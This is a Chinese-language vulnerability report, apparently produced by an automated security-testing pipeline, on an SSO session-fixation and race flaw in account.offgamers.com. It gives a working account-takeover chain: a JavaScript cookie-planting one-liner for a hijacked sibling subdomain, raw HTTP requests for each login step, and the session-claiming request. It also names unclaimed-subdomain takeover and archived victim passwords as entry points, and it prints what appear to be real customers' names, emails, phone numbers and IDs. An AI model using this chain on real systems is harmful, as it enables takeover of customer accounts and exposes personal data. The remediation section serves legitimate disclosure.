# 严重漏洞正式报告 — account.offgamers.com SSO 会话固定导致账号接管

- 报告对应：finding_id **324** / 探索节点 **17552** / 资产 id **1567**（account.offgamers.com）
- 目标：https://account.offgamers.com（Akamai 边缘 + 回源 PHP/Yii 自建 SSO，reCAPTCHA v2 + 邮件 Device PIN 二次因子）
- 漏洞类别：认证绕过 / 会话固定（auth-bypass / session-fixation）
- 定级：**Critical**（完整接管任意客户账号并取得 90 天设备信任，属于"长期控制"；单账号资金动作需另经支付凭据，故未声称已直接转账）
- 证据时间：2026-11-19 05:40–15:39 UTC（本报告基于当时真实执行并落盘的原始报文，未做任何新攻击）

---

## 一、摘要（可直接引用）

account.offgamers.com 的自建 SSO 直接采用客户端提交的 `OGMAUTHV1` 作为服务端会话标识，且在「口令校验通过」与「设备 PIN 校验通过」两个关键节点均不轮换、不下发新 Cookie。任一 `*.offgamers.com` 兄弟子域都能写入 `Domain=offgamers.com` 的同名 Cookie，从而把攻击者自选的会话键 K 固定进受害者浏览器。受害者在被固定的会话上完成口令 + 邮件 Device PIN 后，认证收口接口 `POST /sso/api/login/session` 只认 Cookie K、不绑定原始客户端；攻击者在受害者浏览器收口前（或同时）用 K 调用该接口，即拿到「Login success + 新的已认证 OGMAUTHV1 + 90 天设备信任 cookie `sa[dc]`」，随后以受害者身份 `GET /profile/index` 返回 User ID、姓名、邮箱，完成账号接管。

- 攻击链：控制/利用一个未认领的兄弟子域（已知 idsupport.offgamers.com Freshdesk 租户未认领，finding 413）→ 写 Domain cookie 固定会话 → 受害者正常登录 → 攻击者抢跑收口 → 接管。
- 影响对象：任意在攻击者固定过的浏览器上完成登录的客户账号（逐受害者触发，非批量）。
- 持久性：`OGMAUTHV1` 在登出时不被清除；`sa[dc]` 有效期 90 天并被服务端当作 Device PIN 的替代凭证。

## 二、受影响资产

| 项 | 内容 |
|---|---|
| 主资产 | https://account.offgamers.com（资产 id 1567） |
| 关键端点 | `POST /sso/api/login/index`、`GET /sso/api/login/data`、`POST /sso/api/otp/verify`、`POST /sso/api/login/session`、`GET /profile/index` |
| 投递面 | 任一 `*.offgamers.com` 子域页面（实例：idsupport.offgamers.com，CNAME 至未认领的 Freshdesk 租户） |
| 会话载体 | `OGMAUTHV1`（host-only 与 Domain=offgamers.com 两种形态）、`sa[dc]=<unix秒>.<32hex>`（HttpOnly，Domain=.account.offgamers.com，Max-Age 7776000） |

## 三、根因（三个叠加缺陷）

1. **服务端接受客户端自选会话 ID**：`OGMAUTHV1` 未做「必须由服务端签发」校验（strict mode 关闭）。攻击者构造从未被服务端签发过的 K，口令校验后服务端把该账号的 pending 态（customers_id、脱敏邮箱/手机号）真实写入 K 绑定的会话，且响应**不下发 Set-Cookie**（不轮换）。
2. **认证收口接口不绑定原始客户端**：`POST /sso/api/login/session` 仅凭 Cookie K 即完成「pending → 已认证」，不校验调用方是否为完成 PIN 的那个浏览器（无一次性 completion token、无 Origin/CSRF 校验、不校验 IP/UA）。于是持有 K 的攻击者可以在 PIN 验证完成后的窗口内抢先收口，把新会话键与设备信任 cookie 收到自己手里。
3. **会话 Cookie 作用域过宽**：`OGMAUTHV1` 没有 `__Host-` 前缀，且服务端会采用 `Domain=offgamers.com` 的同名 Cookie，使任一兄弟子域都可以覆盖/注入该会话键；同时登出 `/sso/logout` 只删除 S3ID/ogm[un]/ogm[uc]，**从不下发 OGMAUTHV1 的删除或覆盖**。

## 四、前置条件

1. 攻击者可向受害者浏览器写入一个 `Domain=offgamers.com` 的 `OGMAUTHV1`：
   - 控制/占用任一 `*.offgamers.com` 子域（finding 413：idsupport.offgamers.com 的 Freshdesk 租户未认领，任何人可注册同名 portal 并借既有 CNAME 在该子域投放内容）；或
   - 在任一 offgamers.com 子域存在脚本执行/HTML 注入。
2. 攻击者掌握受害者口令（已证口令可通过：finding 6002 的存档凭据；或撞库/复用）。
3. 受害者在该浏览器上完成一次正常登录（口令 + 邮件 Device PIN），且此前该浏览器**没有** account.offgamers.com 的 host-only `OGMAUTHV1`（Chrome 会先发旧的 host-only，服务端取第一枚 → 固定失败，属已知免疫条件）。
4. 攻击者需在「PIN 验证成功」到「受害者客户端调用 login/session 收口」之间赢得窗口（可高频轮询；若受害者客户端先收口，旧 K 立即失效）。

## 五、复现步骤（照着做即可重现；请求/响应均为实测原文摘录）

> 测试环境说明：投递面用本地 HTTPS（CN=idsupport.offgamers.com 自签）+ Playwright `--host-resolver-rules="MAP idsupport.offgamers.com 127.0.0.1"` 模拟已被接管的兄弟子域；真实利用时把这一步换成在 idsupport.offgamers.com 上投递同名 JS。账号均为自建测试账号。

### 步骤 0：攻击者选定会话键 K

```
K = kq3m8p2v7t5n9r4s6u1wjazz27     # 26 位 [0-9a-v]，服务端从未签发
```

### 步骤 1：兄弟子域写入 Domain=offgamers.com 的同名 Cookie（投递）

在 `*.offgamers.com` 子域页面执行：
```js
document.cookie = "OGMAUTHV1=kq3m8p2v7t5n9r4s6u1wjazz27; Domain=offgamers.com; Path=/";
```
实测结果：Cookie jar 中出现 `{name: OGMAUTHV1, value: K, domain: .offgamers.com, path: /}`。

### 步骤 2：确认服务端采纳 K（跨子域会话固定成立）

```http
GET /sso/api/login/data HTTP/2
Host: account.offgamers.com
Cookie: OGMAUTHV1=kq3m8p2v7t5n9r4s6u1wjazz27
```
响应（实测，不同账号不同）：
```
HTTP/2 200
content-length: 254
{"status":200,"message":"Data","data":{"customer":{"customers_id":9395122},"remember_me":false,"country":{...},"hp":"01030067702","hp_encoded":"01*******02","email_encoded":"mo*******@gmail.com"}}
```
阴性对照（从未认证的 K2）：同接口返回 `200 / 41B / {"status":200,"message":"Data","data":[]}`。
→ 证明 K 已被服务端接受为真实 pending 会话，而非任意值都回显。

### 步骤 3：受害者在被固定的会话上提交口令

```http
POST /sso/api/login/index HTTP/2
Host: account.offgamers.com
Content-Type: application/json
Cookie: OGMAUTHV1=kq3m8p2v7t5n9r4s6u1wjazz27

{"type":"email","username":"<victim@example>","password":"<victim password>","remember_me":false,"recaptcha_token":"<fresh v2 token>"}
```
响应（实测）：
```
HTTP/2 200
content-length: 1212
{"status":301,"message":"Required new device pin","data":{"customer":{"customers_id":9968406,...,"customers_email_address":"...","customers_telephone":"7481732415",...},"redirect_url":"login/otp-verify"}
```
**响应无任何 Set-Cookie** → 会话键 K 不被轮换，pending 态绑定在被固定的 K 上。

### 步骤 4：受害者完成邮件 Device PIN

```http
POST /sso/api/otp/verify HTTP/2
Host: account.offgamers.com
Content-Type: application/json
Cookie: OGMAUTHV1=kq3m8p2v7t5n9r4s6u1wjazz27

{"via":"email","answer":"<6 位 Device PIN>","type":"login"}
```
响应（实测）：
```
HTTP/2 200
content-length: 53
{"status":200,"message":"Verified Success","data":[]}
```
**同样无 Set-Cookie** → PIN 通过后 K 仍是唯一会话标识。

### 步骤 5（决定性）：攻击者用 K 抢跑认证收口

攻击者从**另一出口 IP/网络**（实测经平台记录代理，响应头首行 `HTTP/1.1 200 Connection Established` 证明与受害者直连路径不同）发送：

```http
POST /sso/api/login/session HTTP/2
Host: account.offgamers.com
Cookie: OGMAUTHV1=kq3m8p2v7t5n9r4s6u1wjazz27
Content-Type: application/json

{}
```
响应（实测原文）：
```
HTTP/2 200
content-length: 76
set-cookie: OGMAUTHV1=995noj6q6kprbmn53pbgm6h274; path=/; HttpOnly;HttpOnly;Secure
set-cookie: sa[dc]=1795102772.e41b4d7c113f4ae25f1066051f87ed8c; expires=Wed, 17-Feb-2027 15:39:32 GMT; Max-Age=7776000; path=/; domain=.account.offgamers.com; httponly;HttpOnly;Secure

{"status":301,"message":"Login success","data":{"redirect_url":"login-all"}}
```
→ 收口接口只认 Cookie K，不校验调用方身份；攻击者直接取得**新的已认证会话键**与 **90 天设备信任 cookie**。

### 步骤 6：攻击者以受害者身份读取账户

```http
GET /profile/index HTTP/2
Host: account.offgamers.com
Cookie: OGMAUTHV1=995noj6q6kprbmn53pbgm6h274
```
响应（实测）：
```
HTTP/2 200
content-length: 44944
...
<span class="avatar-text">Marcus</span>
<span class="avatar-text-small">User ID: 9968406</span>
... "Marcus Denholm" ... "j.annalyngrotas.o@gmail.com" ...
```
sha256(`r11_att_profile.body`) = `159ed70fa63657cf4aef54638a1f427f3e361a2fcbcaf7b7ff500f12e1daf367`
→ 账号接管成立。

### 步骤 7：阴性/机理对照（界定利用条件）

- 若由**受害者客户端先调用** `login/session`：旧 K 立即失效 —— `GET /profile/index` 带 K 返回 `302 location: /sso/login`；`GET /sso/api/login/data` 带 K 返回 `41B {"data":[]}`。
- 若受害者**已持有** account.offgamers.com 的 host-only OGMAUTHV1：Chrome 先发 host-only、后发 Domain cookie，PHP 取第一枚 → 服务端采用旧 host-only，K 不生效（`41B data:[]`）。此场景免疫。
- 阴性对照（未绑定的 K2）读取 login/data 恒为 `41B data:[]`，排除"任意值都回显"。

### 步骤 8：会话留存观察

`GET /sso/logout`（Cookie: K）→ `302 /sso/login`，仅删除 S3ID / ogm[un] / ogm[uc]，**不下发任何 OGMAUTHV1 删除/覆盖**；随后带 K 再读 `login/data` 仍返回 254B pending 数据。即会话固定状态可跨登出存活。

## 六、证据链（原始制品，可复核）

| 内容 | 文件 | 关键内容 |
|---|---|---|
| 跨子域投递（浏览器级） | `/opt/artex/data/tasks/7/i17510/{browser_result.json,browser_result_C.json,EVIDENCE-delivery.md}` | `document.cookie` 写入 domain=.offgamers.com；场景 A 导航 account 时请求头 `Cookie: OGMAUTHV1=K`，响应 254B pending；场景 C 出现 host-only 在前 → 41B 空（免疫边界） |
| 接收并绑定自选键 | `/opt/artex/data/tasks/7/i17480/{b_post.json,b_getdata.json,b_ctl.json}` | login/index 200/1204B `Required new device pin` 无 Set-Cookie；login/data 254B（K）vs 41B（K2） |
| 口令 + PIN 阶段不轮换 | `/opt/artex/data/tasks/7/i23402/{r8_login.hdr,r8_login.body,r9_otp.hdr,r9_otp.body}` | 两次响应均无 set-cookie；status 301 / Verified Success |
| 收口竞态与设备信任下发 | `/opt/artex/data/tasks/7/i23402/{r10_att_session.hdr,r10_att_session.body,race_result.json,flow_race.py}` | 代理出口调用 login/session → 200/76B Login success + `OGMAUTHV1=995noj…` + `sa[dc]=1795102772.e41b4d7c…`（Max-Age=7776000） |
| 接管证明 | `/opt/artex/data/tasks/7/i23402/{r11_att_profile.hdr,r11_att_profile.body}` | 200/44944B，含 User ID 9968406 / Marcus Denholm / 邮箱 |
| 受害者先收口则失效 | `/opt/artex/data/tasks/7/i23402/{r4_session.hdr,r5_victim_profile.hdr,r6_k_profile.hdr,r7_k_data.body}` | 旧 K → 302 /sso/login，login/data 41B |
| 登出不清会话 | `/opt/artex/data/tasks/7/i17510/{h_logout.txt,b_after_logout.json,h_after_logout.txt}` | 302 + 仅删 S3ID/ogm[un]/ogm[uc]；K 仍可读 254B |

## 七、影响分析

### 已实测（observed）
- 以受害者身份读取 `/profile/index`：User ID、姓名、邮箱（200 / 44944B）。
- 取得新的已认证 `OGMAUTHV1`，会话可用且与攻击者出口网络无关（攻击者经代理不同出口仍可读）。
- 取得 `sa[dc]`（90 天设备信任凭证，服务端用它替代 Device PIN；见 finding 17552/19820）。
- 登出不清除 `OGMAUTHV1`，固定态可跨登出持续。

### 可延伸（同应用已单独验证，需在本链上按同一会话复跑后才算实测）
- **手机号改绑**：认证会话下 `POST /profile/security type=change-phone` 只需新号码的 SMS 令牌，不校验原绑定号后 4 位（finding 9157 / 227 已实测）。接管后可将受害者手机号改为攻击者号码，长期收走短信 OTP 并锁定找回通道。
- **订单/地址簿/余额读取**：认证态可经 www 的 SSO 桥（`/sso/login-all` → `www /sso/setID`）进入 www 账户页（finding 21513 的同类桥已实测）。
- **持久化与二次因子绕过**：掌握口令 + `sa[dc]` 可在后续登录跳过 Device PIN；若受害者改口令，设备信任是否自动失效**未实测**（建议按"不失效"从严重侧假设，修复项中加固）。

### 未主张
- 未对真实第三方客户执行；未执行密码修改、真实支付、资金操作；不主张"可批量导出 PII"（本链是逐受害者会话固定，非批量）。
- 未验证"口令修改后 sa[dc] 仍有效"这一具体点（仅知 cookie 有效期 90 天、且服务端接受其为 PIN 替代）。

## 八、利用限制与证伪条件

**限制**
1. 需要控制/利用一个 offgamers.com 兄弟子域（或同域脚本执行）作为投递面。
2. 需要受害者口令。
3. 受害者浏览器不能已持有 account.offgamers.com 的 host-only `OGMAUTHV1`（否则服务端取第一枚，固定失败）。
4. 需要在 PIN 通过后、受害者客户端收口前赢得竞争窗口；受害者先收口则旧 K 失效。攻击者可高频轮询提高命中，但不保证 100%。
5. 需要受害者完成一次真实登录（口令 + PIN），不能对"从不登录的用户"直接生效。

**证伪条件（若出现即本报告结论作废）**
- 浏览器导航 account 时未随请求发送 Domain cookie；或服务端对自选 K 返回与未绑定 K2 同形的 `41B data:[]`；
- `POST /sso/api/login/session` 对仅持 K 的外部客户端返回非 `Login success` / 不下发新 Set-Cookie；
- 新键 `GET /profile/index` 不含受害者 User ID；
- 上述任一均已被实测逐条排除。

## 九、修复建议（按优先级）

1. **会话 ID 必须服务端签发**：开启 `session.use_strict_mode=1`，拒绝任何未经服务端创建的会话 ID；在访问登录页、口令通过、PIN 通过、收口四个节点全部 `session_regenerate_id(true)`，绝不沿用客户端提交的会话键。
2. **收口接口绑定原始客户端**：`POST /sso/api/login/session` 增加一次性、服务端存储的 completion token（在 PIN 验证成功时只发给完成 PIN 的客户端），要求同会话 + 同 token + `Origin/Referer` 校验，且**首次使用即失效**；PIN 验证成功后立即轮换会话 ID 并将 pending 态迁移到新键，旧键作废。
3. **Cookie 作用域加固**：会话 Cookie 改为 `__Host-` 前缀（无 Domain、Path=/、Secure、HttpOnly），`SameSite=Lax/Strict`；认证 Cookie 不得在 offgamers.com 全 registrable domain 共享；退出登录时服务端销毁会话并下发删除 Cookie；对同名多值 Cookie 做严格校验（拒绝非服务端签发的值）。
4. **设备信任凭证加固**：`sa[dc]` 缩短 TTL、绑定账号+设备+网络并在口令修改、手机号改绑、退出所有设备时失效；签发必须绑定完成登录的客户端。
5. **消除投递面**：清理未认领的子域（idsupport.offgamers.com → Freshdesk CNAME，finding 413），建立子域接管监控；即使 cookie 作用域收窄，也应移除可被子域覆盖的路径。
6. **数据最小化**：口令校验通过的 pending 响应当前会回传完整客户对象（含 `customers_password` 的 md5:salt 与未脱敏 `customers_telephone`），应只返回流程必需字段（如脱敏邮箱/手机号后 4 位）。
7. **检测与响应**：对同一 `OGMAUTHV1` 在短时间内来自不同 IP/UA 的使用告警（尤其是 login/session 与随后 profile 读取跨网络），并对已泄露的 `sa[dc]` 支持全量吊销。

## 十、与现有 finding 324 reproduction 字段的差异（需替换）

现有 finding 324 的 reproduction 仍是早期版本（只到"pending 态 254B，未投 PIN、未取他人认证会话"），与本报告已验证的收口竞态接管**不一致**。交付时应以本报告第五章的 8 个步骤替换，核心新增为：
- 步骤 3/4 均无 Set-Cookie（键不轮换，不只是"口令阶段不轮换"）；
- 步骤 5 攻击者从不同出口调用 `login/session` 成功并取得新键 + `sa[dc]`；
- 步骤 7 补充"受害者先收口则旧 K 失效"的竞态边界；
- 明确投递面为兄弟子域写 Domain cookie（idsupport / finding 413）。